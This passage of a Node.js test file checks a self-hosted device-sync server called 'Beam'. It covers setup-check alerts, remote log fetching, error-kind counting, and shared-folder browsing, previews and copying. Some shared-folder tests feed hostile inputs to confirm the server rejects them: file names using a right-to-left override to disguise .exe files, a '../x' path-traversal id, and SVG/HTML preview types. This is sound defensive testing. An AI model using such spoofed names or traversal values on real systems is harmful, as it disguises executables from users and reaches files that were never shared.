    const pc = (id, name, version, ip) => app(K, id, name, 'windows', { 'X-Beam-App-Version': version, ...from(ip) });
    const up = pc('uptodate120', 'Office PC', '1.14.0', '100.64.22.1');
    const behind = pc('behindpc120', 'Shop Desktop', '1.13.0', '100.64.22.2');
    const off = pc('offbyuser12', 'Spare PC', '1.14.0', '100.64.22.3');
    for (const h of [up, behind, off]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const status = (h, body) => s.req('PUT', '/api/devices/me/status', { headers: json(h), body: JSON.stringify(body) });
    assert.equal((await status(up, { startsWithWindows: true, startWanted: true })).status, 204);
    assert.equal((await status(behind, { startsWithWindows: false, startWanted: true })).status, 204);
    assert.equal((await status(off, { startsWithWindows: false, startWanted: false })).status, 204, 'turned off on purpose: not a problem');
    assert.equal((await status(up, { startsWithWindows: 'yes' })).status, 400);
    fs.writeFileSync(path.join(s.dist, 'Beam.exe'), crypto.randomBytes(1000));
    fs.writeFileSync(path.join(s.dist, 'Beam.exe.json'), JSON.stringify({ version: '1.14.0' }));
    assert.ok((await s.req('GET', '/api/info', { headers: up })).json.features.includes('setup-check'));
    behindStream = await openEvents(s.port, behind); // (behind and online: it should have updated by now)
    await behindStream.wait('hello');
    await sleep(800); // (past the run 0.5 s after the start, which saw none of this)

    let r = (await s.req('GET', '/api/setup?refresh=1', { headers: up })).json;
    const byId = id => r.checks.find(c => c.id === id);
    assert.deepEqual(pick(byId('boot'), ['ok', 'detail']), { ok: true, detail: 'Beam: task "Beam server" at boot' });
    assert.equal(byId('backups').ok, null, 'none yet, and not due');
    assert.equal(byId('disk').ok, true);
    assert.equal(byId('https').ok, null, 'no address known yet');
    assert.deepEqual(pick(byId('versions'), ['ok', 'detail']), { ok: false, detail: 'Shop Desktop (1.13.0): Beam for Windows 1.14.0 is out' });
    assert.deepEqual(pick(byId('autostart'), ['ok', 'detail']), { ok: false, detail: 'Not on Shop Desktop' });
    assert.match(byId('autostart').fix, /Start Beam when I sign in to Windows/);
    const setupAlerts = async () => (await s.req('GET', '/api/alerts', { headers: up })).json.alerts.filter(a => a.kind === 'setup');
    let alerts = await waitFor(async () => { const a = await setupAlerts(); return a.length >= 2 && a; });
    assert.ok(alerts.some(a => /^Setup check: Not on Shop Desktop \(“Beam starts with Windows on each PC”\)\. On that PC:/.test(a.text)), JSON.stringify(alerts));
    await sleep(300);
    r = (await s.req('GET', '/api/setup?refresh=1', { headers: up })).json;
    assert.equal((await setupAlerts()).length, 2, 'once while it stays wrong');
    // fixed: re-armed; wrong again: alerted again
    await status(behind, { startsWithWindows: true });
    await sleep(300);
    r = (await s.req('GET', '/api/setup?refresh=1', { headers: up })).json;
    assert.equal(byId('autostart').ok, true);
    await status(behind, { startsWithWindows: false });
    await sleep(300);
    await s.req('GET', '/api/setup?refresh=1', { headers: up });
    alerts = await setupAlerts();
    assert.equal(alerts.filter(a => /Beam starts with Windows on each PC/.test(a.text)).length, 2, JSON.stringify(alerts));
    // the server's task not at boot (or missing)
    fs.writeFileSync(tasksFile, JSON.stringify([{ name: 'Beam server', command: `"${process.execPath}" "${SERVER}"`, boot: false, enabled: true }]));
    await sleep(300);
    r = (await s.req('GET', '/api/setup?refresh=1', { headers: up })).json;
    assert.deepEqual(pick(byId('boot'), ['ok', 'detail']), { ok: false, detail: 'Beam: task "Beam server", not at boot' });
    // alerts can be turned off (logged only)
    assert.equal((await s.req('PATCH', '/api/settings', { headers: json(up), body: JSON.stringify({ alerts: { setup: false } }) })).json.alerts.setup, false);
    // a PC that's behind but off isn't a problem (it updates when it connects)
    behindStream.close();
    await sleep(500);
    r = (await s.req('GET', '/api/setup?refresh=1', { headers: up })).json;
    assert.deepEqual(pick(byId('versions'), ['ok', 'detail']), { ok: null, detail: 'Shop Desktop (1.13.0, off): Beam for Windows 1.14.0 is out' });
  } finally { behindStream?.close(); await s.stop(); }
});

test('1.20 a PC’s log from anywhere: asked through the server, answered by the PC’s app, kept nowhere', async () => {
  const s = await startServer('log120', 8796);
  try {
    const K = s.key;
    const laptop = app(K, 'laptop00120', 'Robin Laptop', 'windows', { 'X-Beam-App-Version': '1.14.0', ...from('100.64.23.5') });
    const shop = app(K, 'shoppc00120', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.14.0', ...from('100.64.23.2') });
    const old = app(K, 'oldpc000120', 'Old PC', 'windows', { 'X-Beam-App-Version': '1.13.0', ...from('100.64.23.3') });
    for (const h of [laptop, shop, old]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('device-logs'));
    const devs = (await s.req('GET', '/api/devices', { headers: laptop })).json.devices;
    assert.equal(devs.find(d => d.id === 'shoppc00120').can.log, true);
    assert.equal(devs.find(d => d.id === 'oldpc000120').can.log, false, 'needs Beam for Windows 1.14');
    assert.match((await post(s, '/api/devices/shoppc00120/log', {}, laptop)).json.error, /Shop Desktop is offline/);

    const st = await openEvents(s.port, shop);
    await st.wait('hello');
    const asked = post(s, '/api/devices/shoppc00120/log', {}, laptop);
    const ev = await st.wait('log-request');
    assert.equal((await post(s, '/api/devices/me/log', { id: ev.data.id, name: 'beam.log', text: 'x' }, laptop)).status, 404, 'only the PC asked answers');
    const text = '2026-10-07 21:00:00.000  Events: connected\n'.repeat(3);
    assert.equal((await post(s, '/api/devices/me/log', { id: ev.data.id, name: 'beam.log', text }, shop)).status, 204);
    let r = await asked;
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(pick(r.json, ['name', 'text', 'size']), { name: 'beam.log', text, size: Buffer.byteLength(text) });
    assert.equal(r.headers['cache-control'], 'no-store');
    assert.match(s.out, /Robin Laptop got Shop Desktop's Beam log/);
    assert.ok(!fs.readdirSync(s.data).some(f => /log/i.test(f) && f !== 'logs'), 'nothing kept in the data folder');
    // too old, no answer in time
    assert.match((await post(s, '/api/devices/oldpc000120/log', {}, laptop)).json.error, /needs Beam for Windows 1\.14\.0 or later/);
    r = await post(s, '/api/devices/shoppc00120/log', {}, laptop);
    assert.equal(r.status, 409);
    assert.match(r.json.error, /didn’t send its log in time/);
    st.close();
  } finally { await s.stop(); }
});

test('1.53 Beam’s own problems: each app’s errors by kind for 14 days, a new kind or a burst alerts (3 a device a day, then one saying so), the server’s own errors too, cleared by hand; Android 1.29 sends its log', async () => {
  // The counting itself (lib/problems.js)
  const P = require(path.join(ROOT, 'lib', 'problems.js'));
  const t0 = new Date(2026, 11, 8, 12).getTime();
  const DAY = 86400e3;
  assert.equal(P.normalizeKind('Catch-up:  ApiException 404\u2028at deadbeef12'), 'Catch-up: ApiException N at H');
  for (const bad of [{}, { problems: 'x' }, { problems: [{ kind: '', count: 1 }] }, { problems: [{ kind: 'x', count: 0 }] }, { problems: [{ kind: 'x', count: 1.5 }] },
    { problems: [{ kind: 'x', count: 1, sample: 3 }] }, { problems: Array.from({ length: 51 }, () => ({ kind: 'x', count: 1 })) }]) {
    assert.throws(() => P.parseReport(bad, t0), /Expected/, JSON.stringify(bad).slice(0, 80));
  }
  let list = P.parseReport({ problems: [{ kind: 'Update: IOException', count: 2, sample: 'disk\nfull', at: t0 + 3600e3 }] }, t0);
  assert.deepEqual(list, [{ kind: 'Update: IOException', count: 2, sample: 'disk full', at: t0 }], 'one line; a time ahead counts as now');
  let r = P.addReport(null, list, t0);
  assert.deepEqual([r.added, r.bursts], [['Update: IOException'], []]);
  assert.deepEqual([P.addReport(r.entry, list, t0).added, P.addReport(r.entry, list, t0).bursts], [[], []], 'known: no alert');
  // 2 a day for 5 days, then 40 today: a burst, said once a day
  let e = P.emptyEntry();
  for (let i = 5; i >= 1; i--) e = P.addReport(e, [{ kind: 'K', count: 2, sample: '', at: t0 - i * DAY }], t0 - i * DAY).entry;
  r = P.addReport(e, [{ kind: 'K', count: 29, sample: '', at: t0 }], t0);
  assert.deepEqual(r.bursts, [], '29 today: under 30');
  r = P.addReport(r.entry, [{ kind: 'K', count: 11, sample: '', at: t0 }], t0);
  assert.deepEqual(r.bursts, ['K'], '40 today, 20 times its usual 2');
  const sum = P.summarize(r.entry, t0);
  assert.deepEqual(pick(sum[0], ['kind', 'total', 'today']), { kind: 'K', total: 50, today: 40 });
  assert.equal(sum[0].days.length, 6);
  assert.deepEqual(P.addReport(r.entry, [{ kind: 'K', count: 50, sample: '', at: t0 }], t0).bursts, [], 'once a day');
  // 14 days kept: a kind not seen since then is gone, and new again
  r = P.addReport(r.entry, [{ kind: 'K', count: 1, sample: '', at: t0 + 20 * DAY }], t0 + 20 * DAY);
  assert.deepEqual(r.added, ['K']);
  assert.equal(P.summarize(r.entry, t0 + 20 * DAY)[0].total, 1);
  // 3 alerts a device a day, then one saying so, then none until tomorrow
  e = P.emptyEntry();
  assert.deepEqual([1, 2, 3, 4, 5].map(() => P.takeAlert(e, t0)), ['yes', 'yes', 'yes', 'last', 'no']);
  assert.equal(P.takeAlert(e, t0 + DAY), 'yes');
  // a bad file: what's readable stays
  const v = P.validate({ devices: { short: { kinds: {} }, shoppc00153: { kinds: { A: { first: 1, last: 2, days: { '2026-12-08': 3, bad: 1 } }, B: { first: 1 } } } }, server: 7 }, id => id.length >= 8);
  assert.deepEqual(v, { devices: { shoppc00153: { kinds: { A: { first: 1, last: 2, days: { '2026-12-08': 3 } } } } }, server: { kinds: {} } });

  // The server: an app's report, the alerts, the list, clearing; the server's own error (a test one at its start)
  const s = await startServer('problems153', 8797, { env: { BEAM_TEST_LOG_ERROR: 'more is not a function' } });
  try {
    const K = s.key;
    const shop = app(K, 'shoppc00153', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.41.0', ...from('100.64.53.2') });
    const phone = app(K, 'phone000153', 'Robin Phone', 'android', { 'X-Beam-App-Version': '1.29.0', ...from('100.64.53.3') });
    const oldPhone = app(K, 'oldphone153', 'Old Phone', 'android', { 'X-Beam-App-Version': '1.28.0', ...from('100.64.53.4') });
    const browser = app(K, 'browser0153', 'Chrome', 'web');
    for (const h of [shop, phone, oldPhone, browser]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: shop })).json.features.includes('problems'));
    const alerts = async () => (await s.req('GET', '/api/alerts', { headers: shop })).json.alerts.filter(a => a.kind === 'problems');
    await waitFor(async () => (await alerts()).length === 1);
    let a = await alerts();
    assert.equal(a[0].device, null);
    assert.equal(a[0].text, 'Beam’s server ran into something new: Test error: TypeError (“more is not a function”)');
    r = (await s.req('GET', '/api/problems?of=server', { headers: shop })).json;
    assert.deepEqual(pick(r.server[0], ['kind', 'total', 'today', 'sample']), { kind: 'Test error: TypeError', total: 1, today: 1, sample: 'more is not a function' });
    assert.deepEqual(r.devices, []);

    const report = (h, problems) => post(s, '/api/devices/me/problems', { problems }, h);
    assert.equal((await report(shop, [{ kind: '', count: 1 }])).status, 400);
    assert.equal((await report(browser, [{ kind: 'x', count: 1 }])).status, 403, 'only Beam’s apps');
    assert.equal((await report(shop, [{ kind: 'Catch-up: ApiException', count: 1, sample: 'HTTP 404 Not Found' }, { kind: 'Remote view: COMException', count: 2, sample: 'Class not registered' }])).status, 204);
    await waitFor(async () => (await alerts()).length === 3);
    a = (await alerts()).filter(x => x.device === 'shoppc00153').map(x => x.text).sort();
    assert.deepEqual(a, ['Beam on Shop Desktop ran into something new: Catch-up: ApiException (“HTTP 404 Not Found”)', 'Beam on Shop Desktop ran into something new: Remote view: COMException (“Class not registered”)']);
    assert.equal((await report(shop, [{ kind: 'Catch-up: ApiException', count: 4, sample: 'HTTP 404 Not Found' }])).status, 204);
    await sleep(300);
    assert.equal((await alerts()).length, 3, 'a known kind: no alert');
    // the third of the day alerts, the fourth says it's the last, the fifth only goes to the log
    assert.equal((await report(shop, ['A', 'B', 'C'].map(k => ({ kind: `Thing ${k}: IOException`, count: 1 })))).status, 204);
    await waitFor(async () => (await alerts()).length === 5);
    a = (await alerts()).map(x => x.text);
    assert.ok(a.some(t => /Thing B: IOException\. More are in its Device info \(no more of these alerts today\)$/.test(t)), JSON.stringify(a));
    assert.ok(a.some(t => /Thing A: IOException$/.test(t)) && !a.some(t => /Thing C/.test(t)), JSON.stringify(a));
    assert.match(s.out, /WARN {2}Beam’s own problems: Beam on Shop Desktop ran into something new: Thing C: IOException/);
    // the list (trusted sign-ins), one device's, the server's
    r = (await s.req('GET', '/api/problems', { headers: phone })).json;
    assert.equal(r.days, 14);
    assert.equal(r.server.length, 1);
    const mine = r.devices.find(d => d.id === 'shoppc00153');
    assert.deepEqual(pick(mine, ['name', 'platform', 'online', 'appVersion']), { name: 'Shop Desktop', platform: 'windows', online: false, appVersion: '1.41.0' });
    assert.deepEqual(pick(mine.problems.find(x => x.kind === 'Catch-up: ApiException'), ['total', 'today', 'sample']), { total: 5, today: 5, sample: 'HTTP 404 Not Found' });
    assert.equal(mine.problems.length, 5);
    assert.equal((await s.req('GET', '/api/problems?of=shoppc00153', { headers: phone })).json.devices.length, 1);
    assert.equal((await s.req('GET', '/api/problems?of=nosuchdev000', { headers: phone })).status, 404);
    // kept across a restart (its file written first: stopping a test server doesn't wait for that)
    await sleep(500);
    await s.stop();
    const s2 = await startServer('problems153', 8797, { keep: true });
    try {
      r = (await s2.req('GET', '/api/problems', { headers: shop })).json;
      assert.equal(r.devices.find(d => d.id === 'shoppc00153').problems.length, 5);
      assert.equal(r.server.length, 1);
      // cleared: one kind, then all of a device's, then the server's; a cleared kind alerts again
      assert.equal((await s2.req('DELETE', '/api/problems', { headers: phone })).status, 400);
      assert.equal((await s2.req('DELETE', `/api/problems?of=shoppc00153&kind=${encodeURIComponent('Remote view: COMException')}`, { headers: phone })).status, 204);
      assert.equal((await s2.req('GET', '/api/problems?of=shoppc00153', { headers: phone })).json.devices[0].problems.length, 4);
      assert.equal((await s2.req('DELETE', '/api/problems?of=shoppc00153', { headers: phone })).status, 204);
      assert.equal((await s2.req('DELETE', '/api/problems?of=server', { headers: phone })).status, 204);
      r = (await s2.req('GET', '/api/problems', { headers: phone })).json;
      assert.deepEqual([r.server, r.devices.find(d => d.id === 'shoppc00153').problems], [[], []]);
      assert.match(s2.out, /Robin Phone cleared a problem of Shop Desktop/);
      // alerts can be turned off (logged only)
      assert.equal((await s2.req('PATCH', '/api/settings', { headers: json(phone), body: JSON.stringify({ alerts: { problems: false } }) })).json.alerts.problems, false);
      const before = (await s2.req('GET', '/api/alerts', { headers: shop })).json.alerts.length;
      assert.equal((await report2(s2, phone, [{ kind: 'Upload: IOException', count: 1 }])).status, 204);
      await sleep(300);
      assert.equal((await s2.req('GET', '/api/alerts', { headers: shop })).json.alerts.length, before);
      assert.match(s2.out, /Beam’s own problems: Beam on Robin Phone ran into something new: Upload: IOException/);

      // Android 1.29 sends its log (1.28 can't)
      const devs = (await s2.req('GET', '/api/devices', { headers: shop })).json.devices;
      assert.equal(devs.find(d => d.id === 'phone000153').can.log, true);
      assert.equal(devs.find(d => d.id === 'oldphone153').can.log, false);
      assert.match((await post(s2, '/api/devices/oldphone153/log', {}, shop)).json.error, /Beam for Android 1\.29\.0 or later/);
      const st = await openEvents(s2.port, phone);
      await st.wait('hello');
      const asked = post(s2, '/api/devices/phone000153/log', {}, shop);
      const ev = await st.wait('log-request');
      assert.equal((await post(s2, '/api/devices/me/log', { id: ev.data.id, name: 'beam.log', text: 'x\n' }, phone)).status, 204);
      assert.equal((await asked).json.text, 'x\n');
      st.close();
    } finally { await s2.stop(); }
  } finally { await s.stop(); }
});

function report2(srv, h, problems) {
  return post(srv, '/api/devices/me/problems', { problems }, h);
}

test('1.26 shared folders: a PC\'s folders, browsed and copied from another device through the server (the PC decides and answers; trusted sign-ins only; names cleaned; nothing kept)', async () => {
  const s = await startServer('files126', 8795);
  try {
    const K = s.key;
    const laptop = app(K, 'laptop00126', 'Robin Laptop', 'windows', { 'X-Beam-App-Version': '1.17.7', ...from('100.64.26.5') });
    const shop = app(K, 'shoppc00126', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.18.0', ...from('100.64.26.2') });
    const old = app(K, 'oldpc000126', 'Old PC', 'windows', { 'X-Beam-App-Version': '1.17.7', ...from('100.64.26.3') });
    for (const h of [laptop, shop, old]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('shared-folders'));
    const devs = (await s.req('GET', '/api/devices', { headers: laptop })).json.devices;
    assert.equal(devs.find(d => d.id === 'shoppc00126').can.files, true);
    assert.equal(devs.find(d => d.id === 'oldpc000126').can.files, false, 'needs Beam for Windows 1.18');
    assert.match((await post(s, '/api/devices/shoppc00126/files', {}, laptop)).json.error, /Shop Desktop is offline/);
    assert.match((await post(s, '/api/devices/oldpc000126/files', {}, laptop)).json.error, /needs Beam for Windows 1\.18\.0 or later/);
    assert.match((await post(s, '/api/devices/laptop00126/files', {}, laptop)).json.error, /this device’s own folders/);

    const st = await openEvents(s.port, shop);
    await st.wait('hello');
    const answer = (ev, body) => post(s, '/api/devices/me/files', { id: ev.data.id, ...body }, shop);
    // (the next request the PC gets, among the events from `at` on)
    const nextAsk = (name, at) => waitFor(() => st.events.slice(at).find(e => e.event === name), 5000);
    // The folders shared with this device (what the PC says; an id that isn't one dropped)
    let at = st.events.length;
    let asked = post(s, '/api/devices/shoppc00126/files', {}, laptop);
    let ev = await nextAsk('files-request', at);
    assert.deepEqual(pick(ev.data, ['by', 'byName', 'share', 'path']), { by: 'laptop00126', byName: 'Robin Laptop', share: '', path: '' }, 'the PC is told who asks');
    assert.equal((await post(s, '/api/devices/me/files', { id: ev.data.id, ok: true, shares: [] }, laptop)).status, 404, 'only the PC asked answers');
    assert.equal((await answer(ev, { ok: true, shares: [{ id: 'a1b2c3d4', name: 'Downloads' }, { id: '../x', name: 'Bad' }] })).status, 204);
    let r = await asked;
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json, { shares: [{ id: 'a1b2c3d4', name: 'Downloads' }] });
    assert.equal(r.headers['cache-control'], 'no-store');
    // A folder in it: its entries, names without control or bidi characters, nameless ones dropped
    at = st.events.length;
    asked = post(s, '/api/devices/shoppc00126/files', { share: 'a1b2c3d4', path: 'Photos/2026' }, laptop);
    ev = await nextAsk('files-request', at);
    assert.equal(ev.data.share, 'a1b2c3d4');
    assert.equal(ev.data.path, 'Photos/2026');
    await answer(ev, { ok: true, share: 'a1b2c3d4', name: 'Downloads', path: 'Photos/2026', more: true, entries: [{ n: 'Sub', dir: true, m: 5 }, { n: 'report‮fdp.exe', s: 10, m: 7, extra: 1 }, { n: '\u0007', s: 1 }, { n: 'bad size', s: -3 }] });
    r = await asked;
    assert.deepEqual(r.json, { share: 'a1b2c3d4', name: 'Downloads', path: 'Photos/2026', entries: [{ n: 'Sub', dir: true, s: 0, m: 5 }, { n: 'reportfdp.exe', s: 10, m: 7 }, { n: 'bad size', s: 0, m: 0 }], more: true });
    // The PC's no: its words and reason, as 403 / 404 / 409
    for (const [reason, status] of [['not-shared', 403], ['not-found', 404], ['made-up', 409]]) {
      at = st.events.length;
      asked = post(s, '/api/devices/shoppc00126/files', { share: 'a1b2c3d4' }, laptop);
      ev = await nextAsk('files-request', at);
      await answer(ev, { ok: false, reason, error: `No (${reason})` });
      r = await asked;
      assert.deepEqual([r.status, r.json.reason, r.json.error], [status, reason === 'made-up' ? 'error' : reason, `No (${reason})`], reason);
    }
    // A copy: the PC sends what it can (an ordinary send, not through here) and says what it left out
    at = st.events.length;
    asked = post(s, '/api/devices/shoppc00126/files/copy', { share: 'a1b2c3d4', path: '', names: ['a.txt', 'b.txt'] }, laptop);
    ev = await nextAsk('files-copy', at);
    assert.deepEqual(pick(ev.data, ['by', 'share', 'path', 'names']), { by: 'laptop00126', share: 'a1b2c3d4', path: '', names: ['a.txt', 'b.txt'] });
    await answer(ev, { ok: true, sending: 1, skipped: [{ n: 'b.txt', why: 'not a file' }] });
    r = await asked;
    assert.deepEqual(r.json, { sending: 1, skipped: [{ n: 'b.txt', why: 'not a file' }] });
    assert.match(s.out, /Robin Laptop asked Shop Desktop for 1 file from a shared folder/);
    // What the asker may send
    for (const [body, what] of [[{ share: 'x' }, 'a share that isn’t an id'], [{ path: 'a'.repeat(1025) }, 'a path too long'], [{ nope: 1 }, 'an unknown field']]) {
      assert.equal((await post(s, '/api/devices/shoppc00126/files', body, laptop)).status, 400, what);
    }
    for (const [body, what] of [[{ share: 'a1b2c3d4', names: [] }, 'no names'], [{ share: 'a1b2c3d4', names: Array(101).fill('a') }, '101 names'], [{ names: ['a'] }, 'no share'], [{ share: 'a1b2c3d4', names: ['a\nb'] }, 'a name with a line break']]) {
      assert.equal((await post(s, '/api/devices/shoppc00126/files/copy', body, laptop)).status, 400, what);
    }
    // A sign-in for this browser session only: no
    await post(s, '/api/password', { password: 'files pass 126' }, laptop);
    const session = cookieValue(await post(s, '/api/login', { secret: 'files pass 126', remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=fsession126' }));
    r = await post(s, '/api/devices/shoppc00126/files', {}, cookie(session, 'fsession126', sameOrigin));
    assert.deepEqual([r.status, r.json.reason], [403, 'temporary']);
    // Four waiting from one device at most; then no answer in time
    at = st.events.length;
    const waiting = [1, 2, 3, 4].map(() => post(s, '/api/devices/shoppc00126/files', {}, laptop));
    await waitFor(() => st.events.slice(at).filter(e => e.event === 'files-request').length >= 4, 3000);
    r = await post(s, '/api/devices/shoppc00126/files', {}, laptop);
    assert.equal(r.status, 429, 'a fifth while four wait');
    for (const w of await Promise.all(waiting)) { assert.equal(w.status, 409); assert.match(w.json.error, /didn’t answer in time/); }
    const kept = fs.readdirSync(s.data).filter(f => f.endsWith('.json')).filter(f => /reportfdp|a1b2c3d4/.test(fs.readFileSync(path.join(s.data, f), 'utf8')));
    assert.deepEqual(kept, [], 'nothing of the folders kept in the data folder');
    st.close();
  } finally { await s.stop(); }
});

test('1.28 shared folders like Explorer: icons, thumbnails, a preview, a search, sub-paths in a copy (Beam for Windows 1.20; what the PC sends checked)', async () => {
  const s = await startServer('files128', 8795);
  try {
    const K = s.key;
    const laptop = app(K, 'laptop00128', 'Robin Laptop', 'windows', { 'X-Beam-App-Version': '1.20.0', ...from('100.64.28.5') });
    const shop = app(K, 'shoppc00128', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.20.0', ...from('100.64.28.2') });
    const old = app(K, 'oldpc000128', 'Old PC', 'windows', { 'X-Beam-App-Version': '1.19.3', ...from('100.64.28.3') });
    for (const h of [laptop, shop, old]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('shared-folders-2'));
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('shared-folders-page'), '1.28.1: the page of its own');
    const devs = (await s.req('GET', '/api/devices', { headers: laptop })).json.devices;
    assert.deepEqual(pick(devs.find(d => d.id === 'shoppc00128').can, ['files', 'files2']), { files: true, files2: true });
    assert.deepEqual(pick(devs.find(d => d.id === 'oldpc000128').can, ['files', 'files2']), { files: true, files2: false });
    const ost = await openEvents(s.port, old);
    await ost.wait('hello');
    let r = await post(s, '/api/devices/oldpc000128/files/icons', { exts: ['.pdf'] }, laptop);
    assert.deepEqual([r.status, r.json.reason], [409, 'old-app']);
    assert.match(r.json.error, /needs Beam for Windows 1\.20\.0 or later/);
    ost.close();

    const st = await openEvents(s.port, shop);
    await st.wait('hello');
    const answer = (ev, body) => post(s, '/api/devices/me/files', { id: ev.data.id, ...body }, shop);
    const nextAsk = (name, at) => waitFor(() => st.events.slice(at).find(e => e.event === name), 5000);
    const png = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex').toString('base64');
    // Icons: the types asked (each once), what comes back only as a type and base64
    let at = st.events.length;
    let asked = post(s, '/api/devices/shoppc00128/files/icons', { exts: ['.pdf', '/', '.pdf'] }, laptop);
    let ev = await nextAsk('files-icons', at);
    assert.deepEqual(pick(ev.data, ['by', 'exts']), { by: 'laptop00128', exts: ['.pdf', '/'] });
    await answer(ev, { ok: true, icons: { '.pdf': png, '/': png, '<b>': png, '.txt': 'not base64!' }, types: { '.pdf': 'PDF ‮Document', '/': 'File folder', '<b>': 'x' } });
    r = await asked;
    assert.deepEqual(r.json, { icons: { '.pdf': png, '/': png }, types: { '.pdf': 'PDF Document', '/': 'File folder' } });
    // Thumbnails: names and px passed on; a name the PC made up with a bidi character dropped
    at = st.events.length;
    asked = post(s, '/api/devices/shoppc00128/files/thumbs', { share: 'a1b2c3d4', path: 'Photos', names: ['a.jpg', 'b.mp4', 'c.txt'], px: 200 }, laptop);
    ev = await nextAsk('files-thumbs', at);
    assert.deepEqual(pick(ev.data, ['share', 'path', 'names', 'px']), { share: 'a1b2c3d4', path: 'Photos', names: ['a.jpg', 'b.mp4', 'c.txt'], px: 200 });
    await answer(ev, { ok: true, thumbs: { 'a.jpg': png, 'b‮4pm.exe': png }, none: ['c.txt'] });
    r = await asked;
    assert.deepEqual(r.json, { thumbs: { 'a.jpg': png }, none: ['c.txt'] });
    // A preview: the bytes as they are, the kind and size in headers
    at = st.events.length;
    asked = s.req('POST', '/api/devices/shoppc00128/files/preview', { headers: json(laptop), body: JSON.stringify({ share: 'a1b2c3d4', path: '', name: '2026/a.png' }), raw: true });
    ev = await nextAsk('files-preview', at);
    assert.equal(ev.data.name, '2026/a.png', 'a name inside a folder (from a search)');
    await answer(ev, { ok: true, kind: 'picture', type: 'image/png', size: 12345, data: png });
    r = await asked;
    assert.equal(r.status, 200);
    assert.equal(Buffer.compare(r.body, Buffer.from(png, 'base64')), 0);
    assert.deepEqual([r.headers['content-type'], r.headers['x-beam-preview'], r.headers['x-beam-size'], r.headers['x-beam-truncated']], ['image/png', 'picture', '12345', undefined]);
    // ...a big one (2 MB: more than other answers may be) and part of a text
    at = st.events.length;
    asked = s.req('POST', '/api/devices/shoppc00128/files/preview', { headers: json(laptop), body: JSON.stringify({ share: 'a1b2c3d4', name: 'log.txt' }), raw: true });
    ev = await nextAsk('files-preview', at);
    const text = Buffer.alloc(2 * 1024 * 1024, 'a');
    assert.equal((await answer(ev, { ok: true, kind: 'text', type: 'text/plain', size: 9e6, truncated: true, data: text.toString('base64') })).status, 204);
    r = await asked;
    assert.deepEqual([r.status, r.body.length, r.headers['x-beam-truncated']], [200, text.length, '1']);
    // ...never a type a page could run (html, svg), and the PC's "no preview" as 415
    for (const [body, status, what] of [[{ ok: true, kind: 'picture', type: 'image/svg+xml', size: 1, data: png }, 409, 'svg'], [{ ok: true, kind: 'text', type: 'text/html', size: 1, data: png }, 409, 'html'], [{ ok: false, reason: 'no-preview', error: 'No preview for that' }, 415, 'no preview']]) {
      at = st.events.length;
      asked = post(s, '/api/devices/shoppc00128/files/preview', { share: 'a1b2c3d4', name: 'x' }, laptop);
      ev = await nextAsk('files-preview', at);
      await answer(ev, body);
      r = await asked;
      assert.equal(r.status, status, what);
    }
    // A big answer when no preview is waited for: refused
    at = st.events.length;
    asked = post(s, '/api/devices/shoppc00128/files/search', { share: 'a1b2c3d4', path: 'Photos', q: ' report ' }, laptop);
    ev = await nextAsk('files-search', at);
    assert.deepEqual(pick(ev.data, ['share', 'path', 'q']), { share: 'a1b2c3d4', path: 'Photos', q: 'report' });
    const big = await answer(ev, { ok: true, results: [], pad: text.toString('base64') });
    assert.ok(big.status === 413 || big.status === 'reset', `a 2.7 MB answer: ${big.status}`); // (cut while still sending, on Linux)
    // A search's results: each with its folder, names cleaned
    await answer(ev, { ok: true, more: true, results: [{ p: '2026/May', n: 'report.pdf', s: 10, m: 7 }, { p: '', n: 'Reports', dir: true, m: 3 }, { p: 'x', n: '' }] });
    r = await asked;
    assert.deepEqual(r.json, { results: [{ p: '2026/May', n: 'report.pdf', s: 10, m: 7 }, { p: '', n: 'Reports', dir: true, s: 0, m: 3 }], more: true });
    // A copy with names inside folders (from a search) and a folder (sent as a .zip)
    at = st.events.length;
    asked = post(s, '/api/devices/shoppc00128/files/copy', { share: 'a1b2c3d4', path: 'Photos', names: ['2026/May/report.pdf', 'Reports'] }, laptop);
    ev = await nextAsk('files-copy', at);
    assert.deepEqual(ev.data.names, ['2026/May/report.pdf', 'Reports']);
    await answer(ev, { ok: true, sending: 2, skipped: [] });
    assert.deepEqual((await asked).json, { sending: 2, skipped: [] });
    // What the asker may send
    for (const [route, body, what] of [
      ['icons', { exts: [] }, 'no types'], ['icons', { exts: ['pdf'] }, 'a type without its dot'], ['icons', { exts: Array.from({ length: 65 }, (_, i) => `.e${i}`) }, '65 types'],
      ['thumbs', { share: 'a1b2c3d4', names: Array(25).fill('a') }, '25 thumbnails'], ['thumbs', { share: 'a1b2c3d4', names: ['a'], px: 300 }, 'px too big'],
      ['preview', { share: 'a1b2c3d4' }, 'no name'], ['preview', { share: 'a1b2c3d4', name: ['a'] }, 'a list for a name'],
      ['search', { share: 'a1b2c3d4', q: '  ' }, 'an empty search'], ['search', { share: 'a1b2c3d4', q: 'a'.repeat(101) }, 'a long search'],
      ['copy', { share: 'a1b2c3d4', names: ['a'.repeat(1025)] }, 'a name too long'],
    ]) assert.equal((await post(s, `/api/devices/shoppc00128/files/${route}`, body, laptop)).status, 400, what);
    st.close();
  } finally { await s.stop(); }
});

// (1.21) A stand-in for GitHub: repos['owner/repo'] = { tag, files: { name: content }, away: { name: url } } answers
// /repos/<o>/<r>/releases/latest; each file downloads through one redirect, as GitHub's do.
async function fakeGithub() {
  const gh = { repos: {}, hits: [] };
  const server = http.createServer((req, res) => {
    const u = new URL(req.url, 'http://github.test');
    gh.hits.push(u.pathname);
    let m = /^\/repos\/([^/]+)\/([^/]+)\/releases\/latest$/.exec(u.pathname);
    if (m) {
